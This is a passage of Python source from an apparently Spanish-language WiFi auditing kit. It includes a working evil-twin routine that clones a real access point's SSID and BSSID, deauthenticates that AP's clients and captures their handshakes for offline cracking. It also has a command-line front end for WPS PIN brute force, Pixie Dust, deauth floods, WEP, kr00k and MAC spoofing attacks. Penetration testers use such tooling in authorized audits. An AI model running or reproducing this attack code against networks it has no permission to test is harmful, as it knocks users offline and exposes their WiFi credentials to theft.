                                        or "WPS PIN: " in texto
                                        and "successful" in texto):
                secreto = f" {pin}" if os.environ.get("AUDITOR_MOSTRAR_SECRETOS") == "1" else ""
                print(t('wifi.wps_pins.pin_accepted', 'PIN aceptado:') + secreto
                      + " (" + t('wifi.wps_pins.see_report', 'ver') + f" {ruta_log})")
                return 0
            print(f"pin {indice}/{limite}: " + t('wifi.wps_pins.pin_rejected', 'rechazado'))
        print((t('wifi.wps_pins.no_pin', 'Ningún PIN por defecto del diccionario fue aceptado')))
        return 1
    finally:
        _ceder(carpeta)



def _clientes_del_csv(csv_path, bssid):
    """MACs de estaciones asociadas a bssid según el CSV de airodump."""
    clientes = set()
    if not Path(csv_path).is_file():
        return clientes
    for linea in Path(csv_path).read_text(errors="replace").splitlines():
        campos = linea.split(",")
        if len(campos) > 6 and campos[0].count(":") == 5 \
                and campos[1].strip().upper() == bssid:
            clientes.add(campos[0])
    return clientes


def evil_capture(interfaz, ssid, bssid, canal, segundos=90, seco=False):
    """Evil twin capturamanos: clona ESSID+BSSID exactos con WPA2, desautentica
    a los clientes del AP real y captura sus handshakes de reintento."""
    if not ssid:
        raise ValueError((t('wifi.evil_capture.missing_ssid', '--ssid es obligatorio (el SSID a clonar)')))
    if not 30 <= segundos <= 300:
        raise ValueError((t('wifi.evil_capture.invalid_duration', '--segundos debe estar entre 30 y 300')))
    if seco:
        print(('Plan: ' + t('wifi.evil_capture.plan', "clonar '{value}' ({detail}, canal {extra}) con WPA2-PSK dummy en {context}, desautenticar clientes y capturar handshakes de reintento durante {item}s", value=ssid, detail=bssid, extra=canal, context=interfaz, item=segundos)))
        return 0
    interfaz = _restaurar_si_monitor(interfaz)
    bssid = validar_objetivo(interfaz, bssid, canal)
    if os.geteuid() != 0:
        raise ValueError((t('wifi.evil_capture.managed_required', 'requiere sudo; la interfaz debe estar en managed (sin monitor) y con NetworkManager suelto')))
    hostapd = binario("hostapd")
    airodump = binario("airodump-ng")
    aireplay = binario("aireplay-ng")
    conversion = binario("hcxpcapngtool")
    iw = binario("iw")
    phy = Path(f"/sys/class/net/{interfaz}/phy80211")
    if not phy.exists():
        raise ValueError((t('wifi.evil_capture.missing_phy', '{value} no tiene phy80211', value=interfaz)))
    phy = phy.readlink().name if hasattr(phy, "readlink") else os.readlink(phy).split("/")[-1]
    os.umask(0o077)
    carpeta = _carpeta_capturas("evilcap_")
    conf = carpeta / "hostapd.conf"
    conf.write_text(
        f"interface={interfaz}\ndriver=nl80211\nbssid={bssid}\n"
        f"ssid={ssid}\n"
        f"hw_mode={'g' if canal <= 14 else 'a'}\nchannel={canal}\n"
        "ieee80211n=1\nwmm_enabled=0\nauth_algs=1\nwpa=2\n"
        "wpa_passphrase=kit-audit-clone-sin-secreto\n"
        "wpa_key_mgmt=WPA-PSK\nwpa_pairwise=CCMP\nrsn_pairwise=CCMP\n",
        encoding="utf-8")
    vif = "kitcap"
    nmcli = shutil.which("nmcli") or shutil.which("nmcli", path="/usr/bin")
    mac_original = ""
    try:
        mac_original = Path(f"/sys/class/net/{interfaz}/address").read_text().strip()
        with open(os.devnull, "wb") as nada:
            if nmcli:
                subprocess.run([nmcli, "device", "set", interfaz, "managed",
                                "off"], stdout=nada, stderr=nada, timeout=15,
                               check=False)
            time.sleep(2)  # NM necesita soltar el nl80211 antes de hostapd
            subprocess.run(["ip", "link", "set", interfaz, "down"],
                           stdout=nada, stderr=nada, timeout=15, check=False)
            subprocess.run(["ip", "link", "set", interfaz, "address", bssid],
                           stdout=nada, stderr=nada, timeout=15, check=False)
        with (carpeta / "hostapd.err").open("w+") as errf:
            # stderr a fichero: con -B el daemon hereda la tubería y un pipe
            # de capture_output bloquearía o perdería el diagnóstico
            arranque = subprocess.run(
                [hostapd, "-B", "-P", str(carpeta / "hostapd.pid"), str(conf)],
                stdout=errf, stderr=errf, timeout=30, check=False)
            if arranque.returncode != 0:
                errf.seek(0)
                raise ValueError((t('wifi.evil_capture.clone_failed', 'hostapd no pudo levantar el clon:') + ' ')
                                 + errf.read().strip()[-300:])
        with open(os.devnull, "wb") as nada:
            creacion = subprocess.run(
                [iw, "phy", phy, "interface", "add", vif, "type", "monitor"],
                stdout=nada, stderr=nada, timeout=15, check=False)
        if creacion.returncode != 0:
            raise ValueError((t('wifi.evil_capture.concurrent_mode_unsupported', 'el chip no permite AP+monitor simultáneos (iw interface add falló): en mt7925 prueba otro canal o reinicia el driver mt7925e')))
        with open(os.devnull, "wb") as nada:
            subprocess.run(["ip", "link", "set", vif, "up"], stdout=nada,
                           stderr=nada, timeout=10, check=False)
            subprocess.run([iw, "dev", vif, "set", "channel", str(canal)],
                           stdout=nada, stderr=nada, timeout=10, check=False)
        cap = carpeta / "reintentos"
        with open(os.devnull, "wb") as nada:
            cazador = subprocess.Popen(
                [airodump, "--bssid", bssid, "-c", str(canal), "-w", str(cap),
                 vif], stdout=nada, stderr=nada, preexec_fn=limitar_captura)
        try:
            time.sleep(12)  # ventana de descubrimiento: quien no esté
            # asociado y visible en el CSV no va a reconectarse nunca
            clientes = _clientes_del_csv(str(cap) + "-01.csv", bssid)
            if clientes:
                print((t('wifi.evil_capture.associated_clients', 'clientes asociados al AP real: {count}:', count=len(clientes)) + " ")
                      + ", ".join(sorted(clientes)))
            else:
                print((t('wifi.evil_capture.no_clients_warning', 'AVISO: 0 clientes asociados tras 12 s de airodump en el canal: el deauth no capturará handshakes si nadie estaba conectado. Conecta un dispositivo al SSID real y repite la prueba')))
            with open(os.devnull, "wb") as nada:
                if clientes:
                    # deauth dirigido por cliente: el broadcast lo traga el
                    # propio clon y a veces ni llega a los asociados
                    for cliente in sorted(clientes)[:8]:
                        subprocess.run(
                            [aireplay, "--deauth", "2", "-a", bssid,
                             "-c", cliente, vif, "--ignore-negative-one"],
                            stdout=nada, stderr=nada, timeout=45,
                            check=False)
                else:
                    subprocess.run(
                        [aireplay, "--deauth", "4", "-a", bssid, vif,
                         "--ignore-negative-one"], stdout=nada, stderr=nada,
                        timeout=45, check=False)
            time.sleep(max(10, segundos - 25))
        finally:
            cazador.terminate()
            cazador.wait(timeout=15)
        pcap = Path(str(cap) + "-01.cap")
        csv = Path(str(cap) + "-01.csv")
        clientes = _clientes_del_csv(csv, bssid)
        hash_22000 = carpeta / "reintentos.22000"
        lineas = 0
        if pcap.is_file():
            with open(os.devnull, "wb") as nada:
                subprocess.run([conversion, "-o", str(hash_22000), str(pcap)],
                               stdout=nada, stderr=nada, timeout=60,
                               check=False)
            if hash_22000.is_file():
                lineas = sum(1 for _ in hash_22000.open())
        print((t('wifi.evil_capture.capture_summary', 'clientes vistos del AP real: {value}; handshakes capturados: {detail}', value=len(clientes), detail=lineas)))
        if lineas:
            print(f"ARTEFACTO={hash_22000}")
            print((t('wifi.evil_capture.crack_hint', 'Crackéalo con: auditor_generico.sh --tipo wifi {value}', value=hash_22000)))
        else:
            print((t('wifi.evil_capture.no_handshakes', 'Sin handshakes: los clientes no reintentaron contra el clon (señal débil o PMF activo en el AP real)')))
        return 0 if lineas else 1
    finally:
        pid = carpeta / "hostapd.pid"
        if pid.is_file():
            try:
                os.kill(int(pid.read_text().strip()), signal.SIGTERM)
            except (ProcessLookupError, ValueError):
                pass
        with open(os.devnull, "wb") as nada:
            subprocess.run([iw, "dev", vif, "del"], stdout=nada, stderr=nada,
                           timeout=10, check=False)
            subprocess.run(["ip", "link", "set", interfaz, "down"],
                           stdout=nada, stderr=nada, timeout=15, check=False)
            if mac_original:
                for _ in range(3):  # hostapd puede tardar en soltar el bdev
                    suelta = subprocess.run(
                        ["ip", "link", "set", interfaz, "address",
                         mac_original], stdout=nada, stderr=nada,
                        timeout=15, check=False)
                    if suelta.returncode == 0:
                        break
                    time.sleep(2)
                    subprocess.run(["ip", "link", "set", interfaz, "down"],
                                   stdout=nada, stderr=nada, timeout=15,
                                   check=False)
            if nmcli:
                subprocess.run([nmcli, "device", "set", interfaz, "managed",
                                "on"], stdout=nada, stderr=nada, timeout=15,
                               check=False)
        _ceder(carpeta)


def _mac_hex(b):
    return ":".join(f"{x:02x}" for x in b)


def _limpiar_ssid(raw):
    try:
        s = raw.decode("utf-8")
    except UnicodeDecodeError:
        s = raw.decode("latin-1")
    return "".join(ch if ch.isprintable() else "?" for ch in s).strip()


def _ies_80211(cuerpo):
    """yield (tag, datos) recorriendo los information elements."""
    i = 0
    while i + 1 < len(cuerpo):
        tag, largo = cuerpo[i], cuerpo[i + 1]
        yield tag, cuerpo[i + 2:i + 2 + largo]
        i += 2 + largo


def _desempaqueta_trama(frame, linktype):
    """802.11 puro a partir del payload del enlace, o None si es corto."""
    if linktype == 127 and len(frame) > 4:          # radiotap
        import struct
        frame = frame[struct.unpack_from("<H", frame, 2)[0]:]
    elif linktype == 119 and len(frame) > 8:        # prism
        import struct
        frame = frame[struct.unpack_from("<I", frame, 4)[0]:]
    elif linktype == 0:                             # ethernet
        frame = frame[14:]
    return frame if len(frame) >= 24 else None


def _endpoint_trama(frame, linktype):
    """(prioridad, essid, bssid, canal) o None. prioridad: 1 beacon/probe
    response (SSID+BSSID+canal), 2 probe/assoc request (SSID+BSSID),
    3 frame de datos (sólo BSSID en addr3)."""
    frame = _desempaqueta_trama(frame, linktype)
    if frame is None:
        return None
    fc = frame[0]
    if fc in (0x80, 0x50) and len(frame) >= 36:     # beacon / probe response
        bssid = _mac_hex(frame[10:16])              # addr2
        essid, canal = None, None
        for tag, datos in _ies_80211(frame[36:]):
            if tag == 0 and essid is None:
                essid = _limpiar_ssid(datos)
            elif tag == 3 and datos and canal is None:
                canal = str(datos[0])
            if essid and canal:
                break
        return 1, essid or "-", bssid, canal or "-"
    if fc in (0x40, 0x00) and len(frame) >= 28:     # probe/assoc request
        bssid = _mac_hex(frame[4:10])               # addr1
        for tag, datos in _ies_80211(frame[24:]):
            if tag == 0:
                essid = _limpiar_ssid(datos)
                if essid:
                    return 2, essid, bssid, "-"
        return None
    if fc & 0x0C == 0x08:                           # data / qos data
        return 3, "-", _mac_hex(frame[16:22]), "-"  # addr3
    if fc in (0xc0, 0xa0) and len(frame) >= 22:     # deauth / disassoc
        return 4, "-", _mac_hex(frame[16:22]), "-"  # addr3 = BSSID
    return None


def _mejor(actual, nueva):
    if nueva is None:
        return actual
    if actual is None or nueva[0] < actual[0]:
        return nueva
    return actual


def _leer_tramas_pcap(fh):
    import struct
    cab = fh.read(24)
    if len(cab) < 24:
        return
    magic = cab[:4]
    if magic in (b"\xd4\xc3\xb2\xa1", b"\x4d\x3c\xb2\xa1"):
        endian = "<"
    elif magic in (b"\xa1\xb2\xc3\xd4", b"\xa1\xb2\x3c\x4d"):
        endian = ">"
    else:
        return
    linktype = struct.unpack_from(endian + "I", cab, 20)[0]
    while True:
        rec = fh.read(16)
        if len(rec) < 16:
            return
        caplen = struct.unpack(endian + "IIII", rec)[2]
        frame = fh.read(min(caplen, 65535))
        if len(frame) < caplen:
            fh.seek(caplen - len(frame), 1)
        r = _endpoint_trama(frame, linktype)
        if r:
            yield r


def _leer_tramas_pcapng(fh):
    import struct
    fh.seek(0)
    linktype = None
    while True:
        cab = fh.read(8)
        if len(cab) < 8:
            return
        tipo, total = struct.unpack("<II", cab)
        if total < 16:
            return
        cuerpo = fh.read(total - 12)
        fh.read(4)
        if tipo == 0x0A0D0D0A and len(cuerpo) >= 16:
            bo = struct.unpack_from("<I", cuerpo, 0)[0]
            if bo != 0x1A2B3C4D:      # byte order inverso: no lo sé leer
                return
        if tipo == 0x00000001 and len(cuerpo) >= 2:
            linktype = struct.unpack_from("<H", cuerpo, 0)[0]
        elif tipo == 0x00000003 and linktype is not None and cuerpo:
            # Simple Packet Buffer (hcxdumptool): datos sin caplen explícito
            r = _endpoint_trama(cuerpo, linktype)
            if r:
                yield r
        elif tipo == 0x00000006 and linktype is not None and len(cuerpo) >= 20:
            caplen = struct.unpack_from("<I", cuerpo, 12)[0]
            r = _endpoint_trama(cuerpo[20:20 + caplen], linktype)
            if r:
                yield r


def _tramas_crudas_pcap(fh):
    import struct
    cab = fh.read(24)
    if len(cab) < 24:
        return
    magic = cab[:4]
    if magic in (b"\xd4\xc3\xb2\xa1", b"\x4d\x3c\xb2\xa1"):
        endian = "<"
    elif magic in (b"\xa1\xb2\xc3\xd4", b"\xa1\xb2\x3c\x4d"):
        endian = ">"
    else:
        return
    linktype = struct.unpack_from(endian + "I", cab, 20)[0]
    while True:
        rec = fh.read(16)
        if len(rec) < 16:
            return
        caplen = struct.unpack(endian + "IIII", rec)[2]
        frame = fh.read(min(caplen, 65535))
        if len(frame) < caplen:
            fh.seek(caplen - len(frame), 1)
        t = _desempaqueta_trama(frame, linktype)
        if t:
            yield t


def _tramas_crudas_pcapng(fh):
    import struct
    fh.seek(0)
    linktype = None
    while True:
        cab = fh.read(8)
        if len(cab) < 8:
            return
        tipo, total = struct.unpack("<II", cab)
        if total < 16:
            return
        cuerpo = fh.read(total - 12)
        fh.read(4)
        if tipo == 0x0A0D0D0A and len(cuerpo) >= 16:
            if struct.unpack_from("<I", cuerpo, 0)[0] != 0x1A2B3C4D:
                return
        if tipo == 0x00000001 and len(cuerpo) >= 2:
            linktype = struct.unpack_from("<H", cuerpo, 0)[0]
        elif tipo == 0x00000003 and linktype is not None and cuerpo:
            t = _desempaqueta_trama(cuerpo, linktype)
            if t:
                yield t
        elif tipo == 0x00000006 and linktype is not None and len(cuerpo) >= 20:
            caplen = struct.unpack_from("<I", cuerpo, 12)[0]
            t = _desempaqueta_trama(cuerpo[20:20 + caplen], linktype)
            if t:
                yield t


def tramas_crudas(ruta):
    """Tramas 802.11 en crudo de un pcap/pcapng (API pública: wifi-kr00k)."""
    with open(ruta, "rb") as fh:
        cab = fh.read(4)
        fh.seek(0)
        lector = (_tramas_crudas_pcapng(fh) if cab == b"\x0a\x0d\x0d\x0a"
                  else _tramas_crudas_pcap(fh))
        yield from lector


def _endpoint_pcap(ruta):
    with open(ruta, "rb") as fh:
        cab = fh.read(4)
        fh.seek(0)
        lector = (_leer_tramas_pcapng(fh) if cab == b"\x0a\x0d\x0d\x0a"
                  else _leer_tramas_pcap(fh))
        mejor = None
        for r in lector:
            mejor = _mejor(mejor, r)
            if mejor is not None and mejor[0] == 1:
                break
        if mejor is None:
            return None
        return mejor[1], mejor[2], mejor[3]


def _endpoint_hccapx(ruta):
    import struct
    with open(ruta, "rb") as fh:
        datos = fh.read(196)
    if len(datos) < 56 or datos[:4] != b"HCPX":
        return None
    largo_ssid = datos[43]
    essid = _limpiar_ssid(datos[11:11 + min(largo_ssid, 32)]) or "-"
    return essid, _mac_hex(datos[44:50]), "-"


def _endpoint_22000(ruta):
    try:
        primera = open(ruta, encoding="utf-8", errors="replace").readline()
    except OSError:
        return None
    campos = primera.strip().split("*")
    if len(campos) < 6 or campos[0] != "WPA":
        return None
    bssid = campos[3]
    if len(bssid) == 12:
        bssid = ":".join(bssid[i:i + 2] for i in range(0, 12, 2))
    # WPA*01*pmkid*MAC_AP*MAC_STA*ESSID   y
    # WPA*02*mic*MAC_AP*MAC_STA*ESSID*ANONCE*EAPOL[*pic]
    raw = campos[5] if len(campos) > 5 else ""
    if raw and len(raw) >= 4 and len(raw) % 2 == 0 \
            and all(c in "0123456789abcdefABCDEF" for c in raw):
        try:
            dec = bytes.fromhex(raw)
            if all(32 <= b < 127 for b in dec):   # hcx hex-encodea el SSID
                raw = dec
        except ValueError:
            pass
    essid = _limpiar_ssid(raw if isinstance(raw, bytes)
                          else raw.encode()) or "-"
    return essid, bssid, "-"


def endpoint_captura(ruta):
    """(essid, bssid, canal) de una captura; None si no es reconocible."""
    import struct as _struct
    ruta = str(ruta)
    bajo = ruta.lower()
    try:
        if bajo.endswith(".22000"):
            return _endpoint_22000(ruta)
        if bajo.endswith(".hccapx"):
            return _endpoint_hccapx(ruta)
        if bajo.endswith((".cap", ".pcap", ".pcapng", ".ivs", ".wpacc")):
            return _endpoint_pcap(ruta)
    except (OSError, IndexError, ValueError, _struct.error):
        return None
    return None


def endpoints_capturas(directorio, recursivo=False):
    """Imprime ruta<TAB>ESSID<TAB>BSSID<TAB>canal por cada captura."""
    dir_ = Path(directorio).expanduser()
    if not dir_.is_dir():
        raise ValueError(t("wifi.validas.missing_dir",
                           "directorio inexistente: {d}", d=dir_))
    sufijos = (".cap", ".pcap", ".pcapng", ".ivs", ".hccapx", ".22000",
               ".wpacc")
    caminante = dir_.rglob if recursivo else dir_.glob
    archivos = sorted(p for p in caminante("*")
                      if p.is_file() and p.suffix.lower() in sufijos)
    for f in archivos:
        e = endpoint_captura(f)
        if e:
            print(f"{f}\t{e[0]}\t{e[1]}\t{e[2]}")
    return 0 if archivos else 3


def _rel(p, base):
    """Ruta relativa al directorio escaneado: con --recursivo hay ficheros
    homónimos en subcarpetas (captura-01.cap ×4) y el solo-nombre miente."""
    try:
        return str(p.relative_to(base))
    except ValueError:
        return str(p)


def capturas_validas(directorio, seco=False, lista=False, recursivo=False):
    """Lista sólo las capturas que producen un 22000 utilizable.

    El conversor falla sin contexto sobre capturas 'Raw 802.11' sin EAPOL ni
    PMKID: este filtro evita probar fichero a fichero desde el analizador.
    Con lista=True imprime sólo las rutas válidas (una por línea, para
    consumo por el menú); con recursivo=True baja a subdirectorios."""
    conversor = shutil.which("hcxpcapngtool")
    if not conversor:
        raise ValueError(t("wifi.validas.missing_hcx",
                           "falta hcxpcapngtool (paquete hcxtools)"))
    dir_ = Path(directorio).expanduser()
    if not dir_.is_dir():
        raise ValueError(t("wifi.validas.missing_dir",
                           "directorio inexistente: {d}", d=dir_))
    sufijos = (".cap", ".pcap", ".pcapng", ".hccapx")
    caminante = dir_.rglob if recursivo else dir_.glob
    archivos = sorted(p for p in caminante("*")
                      if p.is_file() and p.suffix.lower() in sufijos)
    if not archivos:
        raise ValueError(t("wifi.validas.no_captures",
                           "ningún .cap/.pcap/.pcapng en {d}", d=dir_))
    if seco:
        print(t("wifi.validas.plan",
                "ensayo: escanear {d} y listar sólo las capturas con hash "
                "válido", d=dir_))
        return 0
    validas = 0
    for f in archivos:
        with tempfile.TemporaryDirectory() as tmp:
            salida = Path(tmp) / "salida.22000"
            try:
                subprocess.run([conversor, "-o", str(salida), str(f)],
                               capture_output=True, text=True, timeout=300)
            except (OSError, subprocess.SubprocessError):
                pass
            pmkid = eapol = 0
            if salida.exists():
                for linea in salida.read_text(errors="replace").splitlines():
                    if linea.startswith("WPA*01*"):
                        pmkid += 1
                    elif linea.startswith("WPA*02*"):
                        eapol += 1
        if pmkid or eapol:
            validas += 1
            if lista:
                print(f)
            else:
                print(t("wifi.validas.valid_ok",
                        "{f}: {n} hash/es válido/s ({p} PMKID, {e} handshake)",
                        f=_rel(f, dir_), n=pmkid + eapol, p=pmkid, e=eapol))
        elif not lista:
            print(t("wifi.validas.valid_no",
                    "{f}: sin hash válido (Raw 802.11 sin EAPOL/PMKID)",
                    f=_rel(f, dir_)))
    if not lista:
        print(t("wifi.validas.summary",
                "{v} de {t} capturas son analizables", v=validas, t=len(archivos)))
    return 0 if validas else 3


def main():
    parser = argparse.ArgumentParser(description=t('wifi.main.description', 'Pruebas WiFi acotadas: bloqueo WPS PIN y adquisición PMKID autorizada.'))
    sub = parser.add_subparsers(dest="accion", required=True)
    for accion in ("wifi-wps-pin", "wifi-pmkid"):
        subparser = sub.add_parser(accion)
        subparser.add_argument("--interfaz", required=True)
        subparser.add_argument("--bssid", required=True)
        subparser.add_argument("--canal", type=int, required=True)
        subparser.add_argument("--dry-run", action="store_true")
        if accion == "wifi-wps-pin":
            subparser.add_argument("--limite-intentos", type=int, default=3)
            subparser.add_argument("--pixie", action="store_true",
                                   help=(t('wifi.main.pixie_help', 'Pixie Dust: crack offline del PIN sin fuerza bruta')))
        else:
            subparser.add_argument("--banda", choices=("2g", "5g"))
            subparser.add_argument("--segundos", type=int, default=30)
            subparser.add_argument("--salida")
    deauth_parser = sub.add_parser("wifi-deauth")
    deauth_parser.add_argument("--interfaz", required=True)
    deauth_parser.add_argument("--bssid", required=True)
    deauth_parser.add_argument("--cliente")
    deauth_parser.add_argument("--golpes", type=int, default=10)
    deauth_parser.add_argument("--canal", type=int)
    deauth_parser.add_argument("--dry-run", action="store_true")
    scan_parser = sub.add_parser("wifi-wps-scan")
    scan_parser.add_argument("--interfaz", required=True)
    scan_parser.add_argument("--canal", type=int)
    scan_parser.add_argument("--segundos", type=int, default=20)
    scan_parser.add_argument("--dry-run", action="store_true")
    escanear_parser = sub.add_parser("wifi-escanear")
    escanear_parser.add_argument("--guardar-en",
                                 help=(t('wifi.main.partial_list_help', 'ruta donde volcar la lista parcial cada 10 s y al interrumpir')))
    escanear_parser.add_argument("--interfaz", required=True)
    escanear_parser.add_argument("--banda", choices=("bg", "a", "abg"), default="abg")
    escanear_parser.add_argument("--segundos", type=int, default=20)
    escanear_parser.add_argument("--forzar", action="store_true")
    escanear_parser.add_argument("--dry-run", action="store_true")
    wpsplinter_parser = sub.add_parser("wifi-wpsplinter")
    wpsplinter_parser.add_argument("--interfaz", required=True)
    wpsplinter_parser.add_argument("--ssid", required=True)
    wpsplinter_parser.add_argument("--salida")
    wpsplinter_parser.add_argument("--dry-run", action="store_true")
    wep_parser = sub.add_parser("wifi-wep")
    wep_parser.add_argument("--interfaz", required=True)
    wep_parser.add_argument("--bssid", required=True)
    wep_parser.add_argument("--canal", type=int, required=True)
    wep_parser.add_argument("--segundos", type=int, default=90)
    wep_parser.add_argument("--dry-run", action="store_true")
    wpa3_parser = sub.add_parser("wifi-wpa3")
    wpa3_parser.add_argument("--interfaz", required=True)
    wpa3_parser.add_argument("--bssid", required=True)
    wpa3_parser.add_argument("--canal", type=int, required=True)
    wpa3_parser.add_argument("--segundos", type=int, default=60)
    wpa3_parser.add_argument("--dry-run", action="store_true")
    kr00k_parser = sub.add_parser("wifi-kr00k")
    kr00k_parser.add_argument("--interfaz")
    kr00k_parser.add_argument("--bssid", required=True)
    kr00k_parser.add_argument("--canal", type=int, default=1)
    kr00k_parser.add_argument("--cliente")
    kr00k_parser.add_argument("--segundos", type=int, default=60)
    kr00k_parser.add_argument("--inyector")
    kr00k_parser.add_argument("--captura")
    kr00k_parser.add_argument("--dry-run", action="store_true")
    twin_parser = sub.add_parser("wifi-evil-twin")
    twin_parser.add_argument("--interfaz", required=True)
    twin_parser.add_argument("--ssid", required=True)
    twin_parser.add_argument("--canal", type=int, default=1)
    twin_parser.add_argument("--segundos", type=int, default=60)
    twin_parser.add_argument("--clave", help="clon WPA2-PSK con esta clave "
                                             "(vacío = AP abierto)")
    twin_parser.add_argument("--dry-run", action="store_true")
    mgt_parser = sub.add_parser("wifi-enterprise")
    mgt_parser.add_argument("--interfaz", required=True)
    mgt_parser.add_argument("--banda", choices=("bg", "a", "abg"), default="abg")
    mgt_parser.add_argument("--segundos", type=int, default=20)
    mgt_parser.add_argument("--forzar", action="store_true")
    mgt_parser.add_argument("--dry-run", action="store_true")
    evilcap_parser = sub.add_parser("wifi-evil-capture")
    evilcap_parser.add_argument("--interfaz", required=True)
    evilcap_parser.add_argument("--ssid", required=True)
    evilcap_parser.add_argument("--bssid", required=True)
    evilcap_parser.add_argument("--canal", type=int, required=True)
    evilcap_parser.add_argument("--segundos", type=int, default=90)
    evilcap_parser.add_argument("--dry-run", action="store_true")
    validas_parser = sub.add_parser("wifi-validas")
    validas_parser.add_argument("--directorio",
                                default=str(_home_usuario() / "capturas_wifi"))
    validas_parser.add_argument("--lista", action="store_true",
                                help="imprimir sólo las rutas válidas "
                                     "(una por línea)")
    validas_parser.add_argument("--recursivo",
                                action=argparse.BooleanOptionalAction,
                                default=True,
                                help="incluir subdirectorios "
                                     "(por defecto sí; --no-recursivo para "
                                     "solo la carpeta raíz)")
    validas_parser.add_argument("--dry-run", action="store_true")
    endpoints_parser = sub.add_parser("wifi-endpoints")
    endpoints_parser.add_argument("--directorio",
                                  default=str(_home_usuario() / "capturas_wifi"))
    endpoints_parser.add_argument("--recursivo", action="store_true")
    krack_parser = sub.add_parser("wifi-krack")
    krack_parser.add_argument("--dry-run", action="store_true")
    pins_parser = sub.add_parser("wps-pins")
    pins_parser.add_argument("--interfaz", required=True)
    pins_parser.add_argument("--bssid", required=True)
    pins_parser.add_argument("--canal", type=int, required=True)
    pins_parser.add_argument("--limite-intentos", type=int, default=10)
    pins_parser.add_argument("--dry-run", action="store_true")
    monitor_parser = sub.add_parser("wifi-monitor")
    monitor_parser.add_argument("--interfaz")
    monitor_parser.add_argument("--accion", dest="accion_monitor",
                                choices=("activar", "desactivar"))
    monitor_parser.add_argument("--listar", action="store_true")
    monitor_parser.add_argument("--forzar", action="store_true")
    monitor_parser.add_argument("--dry-run", action="store_true")
    reset_parser = sub.add_parser("wifi-reset")
    reset_parser.add_argument("--interfaz")
    reset_parser.add_argument("--con-driver", action="store_true",
                              help=(t('wifi.main.rebind_help', 'además del down/up, rebind completo del driver PCI (tarjeta colgada)')))
    reset_parser.add_argument("--dry-run", action="store_true")
    connect_parser = sub.add_parser("wifi-conectar")
    connect_parser.add_argument("--ssid", required=True)
    connect_parser.add_argument("--pass", dest="clave",
                                help=(t('wifi.main.password_help', 'sin eco en terminal si se omite')))
    connect_parser.add_argument("--interfaz")
    connect_parser.add_argument("--script",
                                help=(t('wifi.main.script_help', 'ruta del guion .sh de reconexión (por defecto ~/wifi-<ssid>.sh)')))
    connect_parser.add_argument("--espera", type=int, default=25)
    connect_parser.add_argument("--dry-run", action="store_true")
    mac_parser = sub.add_parser("wifi-mac")
    mac_parser.add_argument("--interfaz")
    mac_parser.add_argument("--mac", help=(t('wifi.main.mac_help', "AA:BB:CC:DD:EE:FF o 'random'")))
    mac_parser.add_argument("--restaurar", action="store_true",
                            help=(t('wifi.main.restore_help', 'devolver la MAC permanente de fábrica')))
    mac_parser.add_argument("--dry-run", action="store_true")
    args = parser.parse_args()
    try:
        if args.accion == "wifi-wps-pin":
            return wps_pin(args.interfaz, args.bssid, args.canal,
                           args.limite_intentos, args.dry_run, args.pixie)
        if args.accion == "wifi-deauth":
            return deauth(args.interfaz, args.bssid, args.cliente,
                          args.golpes, args.dry_run, args.canal)
        if args.accion == "wifi-wps-scan":
            return wps_scan(args.interfaz, args.canal, args.segundos, args.dry_run)
        if args.accion == "wifi-escanear":
            return wifi_escanear(args.interfaz, args.banda, args.segundos,
                                 args.forzar, args.dry_run, args.guardar_en)
        if args.accion == "wifi-wpsplinter":
            return wifi_wpsplinter(args.interfaz, args.ssid, args.salida, args.dry_run)
        if args.accion == "wifi-wep":
            return wep(args.interfaz, args.bssid, args.canal, args.segundos,
                       args.dry_run)
        if args.accion == "wifi-wpa3":
            return wpa3(args.interfaz, args.bssid, args.canal, args.segundos,
                        args.dry_run)
        if args.accion == "wifi-kr00k":
            return kr00k(args.interfaz, args.bssid, args.canal,
                         cliente=args.cliente, segundos=args.segundos,
                         inyector=args.inyector, captura=args.captura,
                         seco=args.dry_run)
        if args.accion == "wifi-evil-twin":
            return evil_twin(args.interfaz, args.ssid, args.canal, args.segundos,
                             args.dry_run, clave=args.clave)
        if args.accion == "wifi-enterprise":
            return enterprise(args.interfaz, args.banda, args.segundos,
                              args.forzar, args.dry_run)
        if args.accion == "wifi-evil-capture":
            return evil_capture(args.interfaz, args.ssid, args.bssid,
                                args.canal, args.segundos, args.dry_run)
        if args.accion == "wifi-validas":
            return capturas_validas(args.directorio, args.dry_run,
                                    lista=args.lista,
                                    recursivo=args.recursivo)
        if args.accion == "wifi-endpoints":
            return endpoints_capturas(args.directorio,
                                      recursivo=args.recursivo)
        if args.accion == "wifi-krack":
            return krack(args.dry_run)
        if args.accion == "wps-pins":
            return wps_pins(args.interfaz, args.bssid, args.canal,
                            args.limite_intentos, args.dry_run)
        if args.accion == "wifi-mac":
            return wifi_mac(args.interfaz, args.mac, args.restaurar,
                            args.dry_run)
        if args.accion == "wifi-conectar":
            return wifi_connect(args.ssid, args.clave, args.interfaz,
                                args.script, args.espera, args.dry_run)
        if args.accion == "wifi-reset":
            return wifi_reset(args.interfaz, args.con_driver, args.dry_run)
        if args.accion == "wifi-monitor":
            if args.listar:
                return listar_interfaces_wifi()
            if not args.interfaz or not args.accion_monitor:
                parser.error((t('wifi.main.missing_monitor_action', 'wifi-monitor requiere --listar, o --interfaz y --accion')))
            return wifi_monitor(args.interfaz, args.accion_monitor, args.forzar, args.dry_run)
        return pmkid(args.interfaz, args.bssid, args.canal, args.banda,
                     args.segundos, args.salida, args.dry_run)
    except (OSError, ValueError, subprocess.TimeoutExpired) as exc:
        parser.error(str(exc))


if __name__ == "__main__":
    raise SystemExit(main())
